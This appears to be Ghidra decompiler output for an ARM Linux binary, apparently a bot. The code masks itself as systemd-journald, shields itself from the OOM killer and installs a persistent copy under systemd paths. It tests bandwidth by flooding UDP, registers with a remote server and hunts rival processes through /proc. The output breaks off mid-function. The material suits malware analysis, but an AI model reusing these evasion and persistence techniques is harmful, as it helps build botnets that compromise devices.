/*
 * Decompilato con Ghidra 11.4.3
 * Programma: dotx.bin
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// Selezione automatica: 9 di 208 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- entry @ 00022898 ----

void processEntry entry(void)

{
  undefined4 *puVar1;
  uint extraout_r12;
  undefined1 in_ZR;
  
  puVar1 = (undefined4 *)FUN_000228bc();
  if ((bool)in_ZR) {
    puVar1 = (undefined4 *)((uint)puVar1 & extraout_r12);
  }
  FUN_00028dac(*(undefined4 *)(DAT_00022900 + 0x228ec),*puVar1,puVar1 + 1,
               *(undefined4 *)(DAT_00022904 + 0x228f4),*(undefined4 *)(DAT_000228fc + 0x228e0),0,0,
               0x228b8);
  return;
}

// ---- FUN_00022f50 @ 00022f50 ----
void FUN_00022f50(int param_1,int *param_2)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  undefined1 *puVar14;
  int iVar15;
  int *piVar16;
  undefined4 *puVar17;
  int iVar18;
  undefined4 uVar19;
  char cVar20;
  byte *pbVar21;
  undefined4 uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  undefined *puVar26;
  int iVar27;
  char *pcVar28;
  longlong *plVar29;
  char *pcVar30;
  uint *puVar31;
  bool bVar32;
  undefined1 in_q4 [16];
  ulonglong uVar35;
  undefined1 auVar33 [16];
  undefined1 auVar34 [16];
  undefined4 uVar36;
  undefined4 uVar37;
  double dVar38;
  undefined8 uVar39;
  undefined8 uVar40;
  longlong lVar41;
  undefined1 *puVar42;
  int local_375c;
  uint local_3758;
  uint local_3754;
  undefined4 local_374c;
  undefined4 local_3748;
  undefined4 local_3740 [4];
  uint local_3730;
  undefined4 local_3540;
  uint local_353c;
  uint local_3538;
  int local_3534;
  int local_34dc;
  undefined1 local_34d8 [256];
  undefined8 local_33d8;
  undefined2 local_33d0;
  undefined8 local_33c8;
  undefined8 uStack_33c0;
  undefined4 local_33b8;
  int local_33b4;
  undefined1 auStack_33a8 [136];
  uint local_3320;
  int iStack_331c;
  ulonglong local_32a8 [511];
  char cStack_22a9;
  int local_22a8;
  char *pcStack_22a4;
  undefined4 local_22a0;
  undefined4 local_229c;
  int local_2298;
  char *pcStack_2294;
  int local_2288;
  char *pcStack_2284;
  int local_2278;
  char *pcStack_2274;
  uint local_2268;
  undefined1 auStack_2264 [508];
  undefined8 local_2068;
  undefined8 uStack_2060;
  int aiStack_2058 [1019];
  undefined1 local_1069;
  undefined4 local_1068;
  undefined4 uStack_1064;
  undefined4 local_1060 [2];
  uint local_1058;
  undefined4 uStack_1054;
  undefined4 uStack_1048;
  undefined4 uStack_1044;
  uint local_1038;
  int iStack_1034;
  undefined8 uStack_68;
  undefined8 uStack_60;
  
  uStack_68 = in_q4._0_8_;
  uStack_60 = in_q4._8_8_;
  FUN_0003026c(0xd);
  FUN_00037fe8(local_34d8,0,0x100);
  if ((1 < param_1) && (*(char *)param_2[1] != '\0')) {
    FUN_00038618(local_34d8,(char *)param_2[1],0xff);
  }
  iVar5 = FUN_0002f364();
  if (-1 < iVar5) {
    if (iVar5 != 0) {
LAB_00024460:
      FUN_00028efc(0);
      FUN_00031104();
      software_interrupt(0);
      do {
        software_interrupt(0);
      } while( true );
    }
    FUN_0003af54();
    FUN_0003026c(1);
    iVar5 = FUN_0002f364();
    if (-1 < iVar5) {
      if (iVar5 != 0) goto LAB_00024460;
      FUN_0003ae3c();
      FUN_00030908();
      for (iVar5 = 0; iVar6 = FUN_0002858c(4), iVar5 < iVar6; iVar5 = iVar5 + 1) {
        FUN_0003ae68(iVar5);
      }
      iVar5 = FUN_00028f2c("/dev/null",2);
      if (iVar5 != -1) {
        FUN_0003aeac(iVar5,0);
        FUN_0003aeac(iVar5,1);
        FUN_0003aeac(iVar5,2);
        if (2 < iVar5) {
          FUN_0003ae68(iVar5);
        }
      }
    }
  }
  uVar7 = FUN_0003add4();
  uVar8 = FUN_0003aee0();
  uVar9 = FUN_0003a714();
  DAT_0005b04c = uVar8 ^ uVar7 ^ uVar9;
  FUN_0003025c(&local_1068);
  FUN_00030240(&local_1068,2);
  FUN_000302b4(0,&local_1068,0);
  FUN_0003026c(0xd);
  FUN_0003026c(0x11);
  FUN_0003026c(1);
  FUN_0003026c(2);
  FUN_0003026c(0xf);
  FUN_0003026c(0xe);
  FUN_0003026c(5);
  FUN_0003026c(0x17);
  FUN_0003026c(3);
  FUN_00028fc0(4,0);
  FUN_00028fc0(0x59616d61,0);
  uVar7 = DAT_0005b04c ^ DAT_0005b04c << 0xd;
  uVar7 = uVar7 ^ uVar7 >> 0x11;
  DAT_0005b04c = uVar7 ^ uVar7 << 5;
  puVar26 = (&PTR_s__lib_systemd_systemd_journald_0001149c)[uVar7 & 0xf];
  FUN_00028fc0(0xf,puVar26);
  uVar7 = FUN_000384f8(puVar26);
  iVar5 = *param_2;
  uVar8 = FUN_000384f8(iVar5);
  if (uVar8 < uVar7) {
    FUN_00038618(iVar5,puVar26,uVar8 - 1);
    *(undefined1 *)(*param_2 + (uVar8 - 1)) = 0;
  }
  else {
    FUN_00038618(iVar5,puVar26);
  }
  if (1 < param_1) {
    param_1 = param_1 + -1;
    piVar16 = param_2 + 1;
    do {
      iVar5 = *piVar16;
      uVar10 = FUN_000384f8(iVar5);
      FUN_00037fe8(iVar5,0,uVar10);
      param_1 = param_1 + -1;
      piVar16 = piVar16 + 1;
    } while (param_1 != 0);
  }
  FUN_000395a4(&local_2068,0,FUN_00025614,0);
  FUN_00039e2c((undefined4)local_2068);
  iVar5 = FUN_0002f364();
  if (iVar5 == 0) {
    FUN_0003af54();
    DAT_0005b050 = FUN_0003aee0();
    uVar39 = FUN_0003add4();
    DAT_0005b05c = (int)((ulonglong)uVar39 >> 0x20);
    DAT_0005b058 = (uint)uVar39;
    FUN_0003af78(5);
    iVar5 = 0;
    pcVar28 = (char *)0x0;
    uVar7 = 0;
    uVar10 = 0;
LAB_00023250:
    do {
      uVar40 = FUN_0003add4();
      uVar39 = CONCAT44(DAT_0005b05c,DAT_0005b058);
      if ((int)(uint)((uint)uVar40 - DAT_0005b058 < 0x78) <=
          (int)((int)((ulonglong)uVar40 >> 0x20) -
               (DAT_0005b05c + (uint)((uint)uVar40 < DAT_0005b058)))) {
        DAT_0005d060 = 0;
        DAT_0005d064 = 0;
        uVar39 = uVar40;
      }
      iVar6 = 0;
      DAT_0005d068 = 0;
      do {
        DAT_0005b05c = (int)((ulonglong)uVar39 >> 0x20);
        DAT_0005b058 = (uint)uVar39;
        iVar11 = FUN_000311dc((&DAT_000114dc)[iVar6],&DAT_000105e6);
        if (iVar11 != 0) {
          iVar12 = FUN_00030f04(&local_1068,0x200,iVar11);
          if (iVar12 != 0) {
            while ((iVar12 = FUN_00030f04(&local_1068,0x200,iVar11), iVar12 != 0 &&
                   (DAT_0005d068 < 0x80))) {
              pbVar21 = (byte *)&local_1068;
              uVar8 = local_1068 & 0xff;
              if (uVar8 != 0) {
                uVar9 = 0;
                while( true ) {
                  while (uVar8 == 9 || uVar8 == 0x20) {
                    pbVar21 = pbVar21 + 1;
                    uVar8 = (uint)*pbVar21;
                  }
                  uVar23 = uVar9;
                  if (uVar8 == 0) break;
                  *(byte **)((int)&local_2068 + uVar9 * 4) = pbVar21;
                  uVar23 = uVar9 + 1;
                  while( true ) {
                    uVar8 = *pbVar21 - 9;
                    if ((uVar8 < 0x18) && ((1 << (uVar8 & 0xff) & 0x800003U) != 0)) break;
                    if (*pbVar21 == 0) goto LAB_000233d4;
                    pbVar21 = pbVar21 + 1;
                  }
                  *pbVar21 = 0;
                  pbVar21 = pbVar21 + 1;
                  uVar8 = (uint)*pbVar21;
                  if ((uVar8 == 0) || (bVar32 = 10 < uVar9, uVar9 = uVar23, bVar32)) break;
                }
LAB_000233d4:
                if ((9 < uVar23) && (lVar41 = FUN_000379f0(aiStack_2058[5],0), lVar41 != 0)) {
                  iVar12 = DAT_0005d068 * 2;
                  DAT_0005d068 = DAT_0005d068 + 1;
                  *(longlong *)(&DAT_0005d070 + iVar12) = lVar41;
                }
              }
            }
          }
          FUN_00030b84(iVar11);
        }
        uVar39 = CONCAT44(DAT_0005b05c,DAT_0005b058);
        iVar6 = iVar6 + 1;
      } while ((iVar6 != 3) && (DAT_0005d068 < 0x80));
      iVar6 = 5;
      do {
        iVar11 = FUN_00028900("/proc");
        if (iVar11 != 0) goto LAB_00023478;
        FUN_0003af78(10);
        iVar6 = iVar6 + -1;
      } while (iVar6 != 0);
    } while( true );
  }
  iVar5 = FUN_000311dc("/proc/self/oom_score_adj","w");
  if (iVar5 != 0) {
    FUN_000317d8("-1000\n",6,1,iVar5);
    FUN_00030b84(iVar5);
  }
  iVar5 = FUN_0003af24("/proc/self/exe",&local_1068,0xfff);
  if (iVar5 < 1) goto LAB_000245f4;
  pcVar28 = "/usr/lib/systemd/systemd-update";
  iVar6 = 1;
  *(undefined1 *)((int)&local_1068 + iVar5) = 0;
  do {
    iVar5 = FUN_000382b8(&local_1068,pcVar28);
    if (iVar5 == 0) {
      FUN_00038618(&DAT_0005f470,pcVar28,0xfff);
      goto LAB_000245b4;
    }
    iVar5 = FUN_00030800(pcVar28,&local_2068);
    if (((iVar5 != 0) ||
        (0 < (int)(aiStack_2058[9] + (uint)(aiStack_2058[8] != 0)) ==
         SBORROW4(-aiStack_2058[9],(uint)(aiStack_2058[8] != 0)))) &&
       (iVar5 = FUN_0002591c(pcVar28), iVar5 == 0)) goto LAB_00024598;
    pcVar28 = *(char **)(&UNK_00011518 + iVar6 * 4);
    iVar6 = iVar6 + 1;
  } while (iVar6 != 6);
  iVar5 = 0;
  do {
    pcVar28 = (char *)(&DAT_00011530)[-iVar5];
    iVar6 = FUN_0002591c(pcVar28);
    if (iVar6 == 0) goto LAB_00024598;
    iVar5 = iVar5 + -1;
  } while (iVar5 != -3);
LAB_000245b4:
  if (DAT_0005f470 != '\0') {
    FUN_000395a4(&local_2068,0,FUN_00025e78,0);
    FUN_00039e2c((undefined4)local_2068);
  }
LAB_000245f4:
  FUN_000251f4();
  local_34dc = 0;
  iVar5 = FUN_000311dc("/proc/meminfo",&DAT_000105e6);
  uVar35 = in_q4._8_8_;
  if (iVar5 != 0) {
    do {
      iVar6 = FUN_00030f04(&local_1068,0x80,iVar5);
      uVar35 = in_q4._8_8_;
      if (iVar6 == 0) goto LAB_00024678;
      iVar6 = FUN_00031a00(&local_1068,"MemTotal: %ld kB",&local_34dc);
      uVar35 = in_q4._8_8_;
    } while (iVar6 != 1);
    local_34dc = (int)(local_34dc + ((uint)(local_34dc >> 0x1f) >> 0x16)) >> 10;
LAB_00024678:
    FUN_00030b84(iVar5);
  }
  if (local_34dc < 1) {
    iVar6 = FUN_0002858c(0x55);
    iVar11 = FUN_0002858c(0x1e);
    iVar5 = iVar6;
    if (0 < iVar6) {
      iVar5 = iVar11;
    }
    if (0 < iVar5) {
      local_34dc = (int)(iVar11 * iVar6 + ((uint)(iVar11 * iVar6 >> 0x1f) >> 0xc)) >> 0x14;
    }
  }
  iVar5 = FUN_00030814(&DAT_00010f8e,&local_3540);
  local_3754 = 0;
  if ((((iVar5 != 0) || (local_3538 == 0 && local_3534 == 0)) ||
      (local_3754 = (uint)((ulonglong)local_353c * (ulonglong)local_3538) >> 0x14 |
                    (local_3534 * local_353c +
                    (int)((ulonglong)local_353c * (ulonglong)local_3538 >> 0x20)) * 0x1000,
      (int)local_3754 < 1)) &&
     ((iVar5 = FUN_00030814("/data",&local_3540), iVar5 == 0 && (local_3538 != 0 || local_3534 != 0)
      ))) {
    local_3754 = (uint)((ulonglong)local_353c * (ulonglong)local_3538) >> 0x14 |
                 (local_3534 * local_353c +
                 (int)((ulonglong)local_353c * (ulonglong)local_3538 >> 0x20)) * 0x1000;
  }
  puVar14 = (undefined1 *)FUN_0002858c(0x54);
  DAT_0005b024 = 0x40;
  if ((int)puVar14 < 2) {
    puVar14 = (undefined1 *)0x1;
  }
  if ((uint)((int)puVar14 << 2) < 0x40) {
    DAT_0005b024 = (int)puVar14 << 2;
  }
  uVar4 = FUN_0002b9bc(0x50);
  iVar5 = 0;
  puVar17 = &DAT_000113d8;
  uVar10 = 0;
  uVar36 = 0;
  uVar37 = 0;
  uVar19 = 0;
  auVar33._8_8_ = 0;
  auVar33._0_8_ = uVar35;
  auVar33 = auVar33 << 0x40;
  do {
    uVar22 = *puVar17;
    *(undefined4 *)((int)&local_2068 + iVar5) = uVar10;
    *(undefined4 *)((int)&local_2068 + iVar5 + 4) = uVar36;
    *(undefined4 *)((int)aiStack_2058 + iVar5) = uVar37;
    *(undefined4 *)((int)aiStack_2058 + iVar5 + 4) = uVar19;
    *(undefined2 *)((int)&local_2068 + iVar5) = 2;
    *(undefined2 *)((int)&local_2068 + iVar5 + 2) = uVar4;
    iVar6 = FUN_0002ba20(2,uVar22,(int)&local_2068 + iVar5 + 4);
    dVar38 = auVar33._0_8_;
    if (iVar6 != 1) goto LAB_000248dc;
    iVar5 = iVar5 + 0x10;
    puVar17 = puVar17 + 1;
  } while (iVar5 != 0x50);
  uVar7 = 0;
  iVar5 = FUN_0002f198(2,2,0);
  if (-1 < iVar5) {
    FUN_00037fe8(&local_1068,0x41,0x578);
    lVar41 = FUN_0003add4();
    iVar6 = (int)((ulonglong)(lVar41 + 2) >> 0x20);
    iVar11 = 0;
    iVar12 = 0;
    while( true ) {
      uVar39 = FUN_0003add4();
      iVar13 = (int)((ulonglong)uVar39 >> 0x20);
      bVar32 = (uint)uVar39 < (uint)(lVar41 + 2);
      if ((int)(iVar13 - (iVar6 + (uint)bVar32)) < 0 ==
          (SBORROW4(iVar13,iVar6) != SBORROW4(iVar13 - iVar6,(uint)bVar32))) break;
      FUN_0002f06c(iVar5,&local_1068,0x578,0,&local_2068 + iVar12 * 2,0x10);
      iVar12 = (iVar12 + 1) % 5;
      bVar32 = 0xfffffa87 < uVar7;
      uVar7 = uVar7 + 0x578;
      iVar11 = iVar11 + (uint)bVar32;
    }
    FUN_0003ae68(iVar5);
    dVar38 = (double)FUN_00022e60(uVar7,iVar11);
    dVar38 = (dVar38 * 8.0) / DAT_00024c58;
  }
LAB_000248dc:
  uVar3 = DAT_00011468;
  uVar2 = DAT_00011460;
  uVar1 = DAT_00011458;
  uVar35 = DAT_00011450;
  uVar40 = DAT_00011428;
  uVar39 = ram0x00011420;
  uVar7 = 0;
  uVar10 = 0;
  uVar36 = 0;
  uVar37 = 0;
  auVar34[8] = s__tmp__upd_00011490[0];
  auVar34[9] = s__tmp__upd_00011490[1];
  auVar34[10] = s__tmp__upd_00011490[2];
  auVar34[0xb] = s__tmp__upd_00011490[3];
  auVar34[0xc] = s__tmp__upd_00011490[4];
  auVar34[0xd] = s__tmp__upd_00011490[5];
  auVar34[0xe] = s__tmp__upd_00011490[6];
  auVar34[0xf] = s__tmp__upd_00011490[7];
  auVar34._0_8_ = dVar38;
  do {
    while( true ) {
      uStack_1064 = 2;
      local_1060[0] = 1;
      local_1068 = uVar7;
      local_1058 = uVar7;
      uStack_1054 = uVar10;
      uStack_1048 = uVar36;
      uStack_1044 = uVar37;
      iVar5 = FUN_0002af3c(&local_1068,&local_2268);
      uVar8 = local_2268;
      if (iVar5 == 0) break;
LAB_00025198:
      FUN_0003af78(5);
    }
    iVar5 = FUN_0002f198(*(undefined4 *)(local_2268 + 4),*(undefined4 *)(local_2268 + 8),
                         *(undefined4 *)(local_2268 + 0xc));
    if (iVar5 == -1 || iVar5 + 1 < 0 != SCARRY4(iVar5,1)) {
      FUN_0002aed0(uVar8);
      goto LAB_00025198;
    }
    local_2068 = uVar2;
    uStack_2060 = uVar3;
    FUN_0002f098(iVar5,1,0x43,&local_2068,0x10);
    local_32a8[0] = uVar35;
    local_32a8[1] = uVar1;
    FUN_0002f098(iVar5,1,0x42,local_32a8,0x10);
    iVar6 = FUN_0002ae9c(iVar5,*(undefined4 *)(uVar8 + 0x14),*(undefined4 *)(uVar8 + 0x10));
    if (iVar6 == -1 || iVar6 + 1 < 0 != SCARRY4(iVar6,1)) {
      FUN_0003ae68(iVar5);
      FUN_0002aed0(uVar8);
      goto LAB_00025198;
    }
    FUN_0002aed0(uVar8);
    puVar17 = local_3740;
    local_3740[0] = 1;
    FUN_0002f098(iVar5,1,9,puVar17,4);
    puVar42 = puVar14;
    FUN_00031968(puVar17,0x200,"REGISTER linux %s %d %ld %ld l4 %.0f %s\n","armv7l",puVar14,
                 local_34dc,local_3754);
    iVar6 = FUN_000384f8(puVar17);
    do {
      if (iVar6 < 1) break;
      iVar11 = FUN_0003afc4(iVar5,puVar17,iVar6);
      iVar6 = iVar6 - iVar11;
      puVar17 = (undefined4 *)((int)puVar17 + iVar11);
    } while (0 < iVar11);
    iVar6 = 0;
    DAT_0005b01c = iVar5;
LAB_00024a9c:
    pcVar28 = (char *)&local_2068;
    iVar11 = FUN_0003aef0(iVar5,&local_1068,1);
    if ((iVar11 == 1) && ((byte)local_1068 != 10)) goto LAB_00024c24;
    pcVar28[iVar6] = '\0';
    if (iVar6 != 0) goto LAB_00024ad4;
    FUN_0003ae68(iVar5);
    DAT_0005b01c = 0xffffffff;
    FUN_0003af78(5);
  } while( true );
LAB_00023478:
  iVar6 = FUN_00028950(iVar11);
  if (iVar6 != 0) {
    if ((0xfffffff5 < *(byte *)(iVar6 + 0x13) - 0x3a) && (iVar6 = FUN_00037a90(), 1 < iVar6)) {
      FUN_00031968(&local_2068,0x40,"/proc/%d/stat");
      iVar12 = FUN_000257e4(&local_2068,&local_1068,0x400);
      if ((iVar12 < 1) ||
         ((iVar12 = FUN_00038868(&local_1068,0x29), iVar12 == 0 ||
          (iVar12 = FUN_00038e98(iVar12 + 1), iVar12 == 0)))) {
        lVar41 = 0;
      }
      else {
        iVar12 = 0x13;
        do {
          iVar13 = FUN_00038e98(0);
          if (iVar13 == 0) {
            lVar41 = 0;
            goto LAB_00023558;
          }
          iVar12 = iVar12 + -1;
        } while (iVar12 != 0);
        lVar41 = FUN_000379f0(iVar13,0);
      }
LAB_00023558:
      local_374c = (undefined4)((ulonglong)lVar41 >> 0x20);
      local_3748 = (undefined4)lVar41;
      FUN_00037fe8(&local_2068,0,0x1000);
      FUN_00037fe8(&local_2268,0,0x200);
      local_22a8 = iVar5;
      pcStack_22a4 = pcVar28;
      local_2298 = iVar5;
      pcStack_2294 = pcVar28;
      local_2288 = iVar5;
      pcStack_2284 = pcVar28;
      local_2278 = iVar5;
      pcStack_2274 = pcVar28;
      local_2268 = uVar7;
      auStack_2264._0_4_ = uVar10;
      FUN_00037fe8(local_32a8,0,0x1000);
      if (DAT_0005b050 != iVar6) {
        if (0 < DAT_0005d060) {
          plVar29 = (longlong *)&DAT_0005b068;
          iVar12 = DAT_0005d060;
          do {
            if (((int)plVar29[-1] == iVar6) && (lVar41 == *plVar29)) goto LAB_00023478;
            iVar12 = iVar12 + -1;
            plVar29 = plVar29 + 2;
          } while (iVar12 != 0);
        }
        if (0 < DAT_0005d064) {
          iVar12 = DAT_0005d064;
          piVar16 = &DAT_0005d470;
          do {
            if (*piVar16 == iVar6) goto LAB_00023478;
            iVar12 = iVar12 + -1;
            piVar16 = piVar16 + 4;
          } while (iVar12 != 0);
        }
        FUN_00031968(&local_1068,0x40,"/proc/%d/exe");
        iVar12 = FUN_0003af24(&local_1068,&local_2068,0xfff);
        if (0 < iVar12) {
          *(undefined1 *)((int)&local_2068 + iVar12) = 0;
        }
        FUN_00031968(&local_1068,0x40,"/proc/%d/cmdline",iVar6);
        FUN_000257e4(&local_1068,&local_2268,0x200);
        FUN_00031968(&local_1068,0x40,"/proc/%d/comm",iVar6);
        iVar13 = FUN_000257e4(&local_1068,&local_22a8,0x40);
        if (((0 < iVar13) && (iVar13 = FUN_000384f8(&local_22a8), iVar13 != 0)) &&
           ((&cStack_22a9)[iVar13] == '\n')) {
          (&cStack_22a9)[iVar13] = '\0';
        }
        FUN_00031968(&local_1068,0x40,"/proc/%d",iVar6);
        iVar13 = FUN_00030800(&local_1068,auStack_33a8);
        if (iVar13 == 0) {
          if (iVar12 < 1) {
            iVar13 = FUN_0003894c(&local_22a8,"s6-supervise");
            if (iVar13 == 0) {
              uVar8 = 2;
LAB_00023818:
              iVar13 = FUN_0003894c(&local_2068,"(deleted)");
              local_3758 = (uint)(iVar12 < 1);
              if (iVar13 != 0) {
                local_3758 = uVar8;
              }
              iVar13 = FUN_00025898(&local_2068);
              if (iVar13 != 0) {
                if (1 < local_3758) goto LAB_00023c3c;
                local_3758 = local_3758 + 1;
              }
              iVar13 = FUN_0003894c(&local_2068,"memfd:");
              if (iVar13 != 0) {
                if (1 < local_3758) goto LAB_00023c3c;
                local_3758 = local_3758 + 1;
              }
              iVar13 = FUN_00030800(&local_2068,&local_1068);
              if ((iVar13 == 0) && ((local_1058 & 2) != 0)) {
                if (1 < local_3758) goto LAB_00023c3c;
                local_3758 = local_3758 + 1;
              }
              iVar13 = FUN_00030320(&local_2068,local_3740);
              if (((iVar13 == 0) && ((local_3730 & 0xf000) == 0xa000)) &&
                 (iVar13 = FUN_0003af24(&local_2068,&local_1068,0xfff), 0 < iVar13)) {
                *(undefined1 *)((int)&local_1068 + iVar13) = 0;
                iVar13 = FUN_00025898(&local_1068);
                if (iVar13 != 0) {
                  if (1 < local_3758) goto LAB_00023c3c;
                  local_3758 = local_3758 + 1;
                }
              }
              iVar13 = FUN_0003894c(&local_2268,"systemd");
              if ((((iVar13 != 0) || (iVar13 = FUN_0003894c(&local_2268,"kthreadd"), iVar13 != 0))
                  || (iVar13 = FUN_0003894c(&local_2268,&DAT_000103bb), iVar13 != 0)) &&
                 ((iVar13 = FUN_0003894c(&local_2068,"systemd"), iVar13 == 0 &&
                  (iVar13 = FUN_0003894c(&local_2068,&DAT_000103bb), iVar13 == 0)))) {
                if (1 < local_3758) goto LAB_00023c3c;
                local_3758 = local_3758 + 1;
              }
              uVar8 = FUN_000384f8(&local_2268);
              if ((1 < uVar8) && (uVar8 = local_2268 & 0xff, uVar8 != 0)) {
                iVar13 = 0;
                iVar15 = 0;
                uVar9 = 0;
                while (uVar23 = uVar9, uVar8 != 0x20 && uVar8 != 0x2f) {
                  if (uVar8 - 0x30 < 10) {
                    iVar13 = iVar13 + 1;
                  }
                  else if ((uVar8 | 0x20) - 0x61 < 0x1a) {
                    uVar8 = FUN_0002889c();
                    uVar23 = uVar8 - 0x69;
                    if (uVar23 != 0) {
                      uVar23 = 1;
                    }
                    uVar24 = (uVar8 & 0xfb) - 0x61;
                    if (uVar24 != 0) {
                      uVar24 = 1;
                    }
                    uVar25 = uVar8 - 0x6f;
                    if (uVar25 != 0) {
                      uVar25 = 1;
                    }
                    uVar8 = uVar8 - 0x75;
                    if (uVar8 != 0) {
                      uVar8 = 1;
                    }
                    iVar15 = iVar15 + (uVar8 & uVar25 & uVar24 & uVar23);
                  }
                  uVar23 = uVar9 + 1;
                  if ((0xe < uVar9) ||
                     (uVar8 = (uint)*(byte *)(((uint)&local_2268 | 1) + uVar9), uVar9 = uVar23,
                     uVar8 == 0)) break;
                }
                if (((5 < uVar23) && (4 < iVar15)) ||
                   ((3 < uVar23 && ((int)(uVar23 - 1) <= iVar13)))) {
                  if (1 < local_3758) goto LAB_00023c3c;
                  local_3758 = local_3758 + 1;
                }
              }
              iVar13 = FUN_0003894c(&local_2068,&DAT_000108de);
              if ((((iVar13 != 0) || (iVar13 = FUN_0003894c(&local_2068,"/bash"), iVar13 != 0)) ||
                  (iVar13 = FUN_0003894c(&local_2068,"busybox"), iVar13 != 0)) &&
                 (iVar13 = FUN_00025898(&local_2268), iVar13 != 0)) {
                if (1 < local_3758) goto LAB_00023c3c;
                local_3758 = local_3758 + 1;
              }
              local_3540 = 0;
              FUN_00031968(local_3740,0x40,"/proc/%d/status",iVar6);
              iVar15 = 0;
              iVar13 = FUN_000257e4(local_3740,&local_1068,0x800);
              if (0 < iVar13) {
                iVar15 = 0;
                pcVar30 = (char *)&local_1068;
                do {
                  if (*pcVar30 == '\0') break;
                  puVar14 = (undefined1 *)FUN_000380f0(pcVar30,10);
                  if (puVar14 != (undefined1 *)0x0) {
                    *puVar14 = 0;
                  }
                  iVar13 = FUN_000385b0(pcVar30,"TracerPid:",10);
                  if (iVar13 == 0) {
                    iVar15 = FUN_00037740(pcVar30 + 10);
                  }
                  else {
                    FUN_00031a00(pcVar30,"VmSize: %lu kB",&local_3540);
                  }
                  pcVar30 = puVar14 + 1;
                } while (puVar14 != (undefined1 *)0x0);
                if (iVar15 != 0) {
                  iVar15 = 1;
                }
              }
              local_3758 = local_3758 + iVar15;
              if (local_3758 < 3) {
                FUN_00031968(local_3740,0x40,"/proc/%d/stat",iVar6);
                iVar13 = FUN_000257e4(local_3740,&local_1068,0x400);
                if ((iVar13 < 1) || (iVar13 = FUN_00038868(&local_1068,0x29), iVar13 == 0)) {
                  local_375c = 0;
                }
                else {
                  iVar13 = FUN_00038e98(iVar13 + 1);
                  if (iVar13 == 0) {
                    local_375c = 0;
                  }
                  else {
                    iVar13 = 0;
                    iVar27 = 1;
                    iVar15 = 0;
                    local_375c = 0;
                    do {
                      if (iVar27 == 0xd) {
                        local_375c = FUN_00037a90();
                      }
                      else if (iVar27 == 0xc) {
                        iVar15 = FUN_00037a90();
                      }
                      else if (iVar27 == 2) {
                        iVar13 = FUN_00037a90();
                      }
                      iVar27 = iVar27 + 1;
                      iVar18 = FUN_00038e98(0);
                    } while (iVar18 != 0);
                    iVar15 = local_375c + iVar15;
                    local_375c = iVar13;
                    if (200000 < iVar15) {
                      if (local_3758 == 2) goto LAB_00023c3c;
                      local_3758 = local_3758 + 1;
                    }
                  }
                }
                if (0 < iVar12) {
                  local_1068 = 0;
                  uStack_1064 = 0;
                  iVar13 = FUN_00028f2c(&local_2068,0);
                  if (iVar13 != -1) {
                    iVar15 = FUN_0003aef0(iVar13,&local_1068,7);
                    FUN_0003ae68(iVar13);
                    if ((3 < iVar15) &&
                       (iVar13 = FUN_0003894c(&local_1068,&DAT_00010cab), iVar13 != 0)) {
                      if (1 < local_3758) goto LAB_00023c3c;
                      local_3758 = local_3758 + 1;
                    }
                  }
                }
                if (DAT_0005d068 != 0) {
                  FUN_00031968(&local_3540,0x40,"/proc/%d/fd",iVar6);
                  iVar13 = FUN_00028900(&local_3540);
                  if (iVar13 != 0) {
                    while (iVar15 = FUN_00028950(iVar13), iVar15 != 0) {
                      if (*(char *)(iVar15 + 0x13) != '.') {
                        FUN_00031968(&local_1068,0x1000,"%s/%s",&local_3540,(char *)(iVar15 + 0x13))
                        ;
                        iVar15 = FUN_0003af24(&local_1068,local_3740,0x7f);
                        if (0 < iVar15) {
                          *(undefined1 *)((int)local_3740 + iVar15) = 0;
                          iVar15 = FUN_00031a00(local_3740,"socket:[%llu]",&local_33b8);
                          if ((iVar15 == 1) && (0 < DAT_0005d068)) {
                            piVar16 = &DAT_0005d070;
                            iVar15 = DAT_0005d068;
                            do {
                              if (*piVar16 == local_33b8 && piVar16[1] == local_33b4) {
                                FUN_000288ac(iVar13);
                                if (1 < local_3758) goto LAB_00023c3c;
                                local_3758 = local_3758 + 1;
                                goto LAB_000240a4;
                              }
                              piVar16 = piVar16 + 2;
                              iVar15 = iVar15 + -1;
                            } while (iVar15 != 0);
                          }
                        }
                      }
                    }
                    FUN_000288ac(iVar13);
                  }
                }
LAB_000240a4:
                iVar13 = FUN_00030800("/etc/ld.so.preload",&local_1068);
                if ((0 < iVar12) && (iVar13 == 0)) {
                  iVar13 = FUN_00025898(&local_2068);
                  if ((iVar13 != 0) || (iVar13 = FUN_0003894c(&local_2068,"(deleted)"), iVar13 != 0)
                     ) {
                    if (1 < local_3758) goto LAB_00023c3c;
                    local_3758 = local_3758 + 1;
                  }
                }
                FUN_00031968(local_3740,0x40,"/proc/%d/environ",iVar6);
                uVar8 = FUN_000257e4(local_3740,&local_1068,0x1000);
                if (10 < (int)uVar8) {
                  iVar13 = 0;
                  do {
                    if ((*(char *)((int)&local_1068 + iVar13) == 'L') &&
                       (iVar15 = FUN_00037ae0((int)&local_1068 + iVar13,"LD_PRELOAD=",0xb),
                       iVar15 == 0)) {
                      if (1 < local_3758) goto LAB_00023c3c;
                      local_3758 = local_3758 + 1;
                      break;
                    }
                    uVar9 = iVar13 + 0xc;
                    iVar13 = iVar13 + 1;
                  } while (uVar9 <= uVar8);
                }
                if (((local_375c == 1) && ((char)local_2268 != '\0')) &&
                   (iVar13 = FUN_0003894c(&local_2268,"systemd"), iVar13 == 0)) {
                  if (1 < local_3758) goto LAB_00023c3c;
                  local_3758 = local_3758 + 1;
                }
                FUN_00031968(local_3740,0x40,"/proc/%d/exe",local_375c);
                iVar13 = FUN_0003af24(local_3740,&local_1068,0xfff);
                if (((0 < iVar13) && (iVar13 = FUN_0003894c(&local_1068,"cron"), iVar13 != 0)) &&
                   (iVar13 = FUN_00025898(&local_2068), iVar13 != 0)) {
                  if (1 < local_3758) goto LAB_00023c3c;
                  local_3758 = local_3758 + 1;
                }
                FUN_00031968(local_3740,0x40,"/proc/%d/maps",iVar6);
                iVar13 = FUN_000311dc(local_3740,&DAT_000105e6);
                if (iVar13 == 0) {
                  bVar32 = true;
                }
                else {
                  uVar8 = 0xffffffff;
                  do {
                    iVar15 = FUN_00030f04(&local_1068,0x100,iVar13);
                    uVar8 = uVar8 + 1;
                    if (iVar15 == 0) break;
                  } while (uVar8 < 2);
                  FUN_00030b84(iVar13);
                  bVar32 = uVar8 == 0;
                }
                iVar13 = iStack_331c;
                uVar8 = local_3320;
